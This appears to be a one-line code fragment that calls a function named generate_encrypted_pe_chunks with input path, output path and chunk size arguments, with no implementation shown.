    generate_encrypted_pe_chunks(input_path, output_path, chunk_size)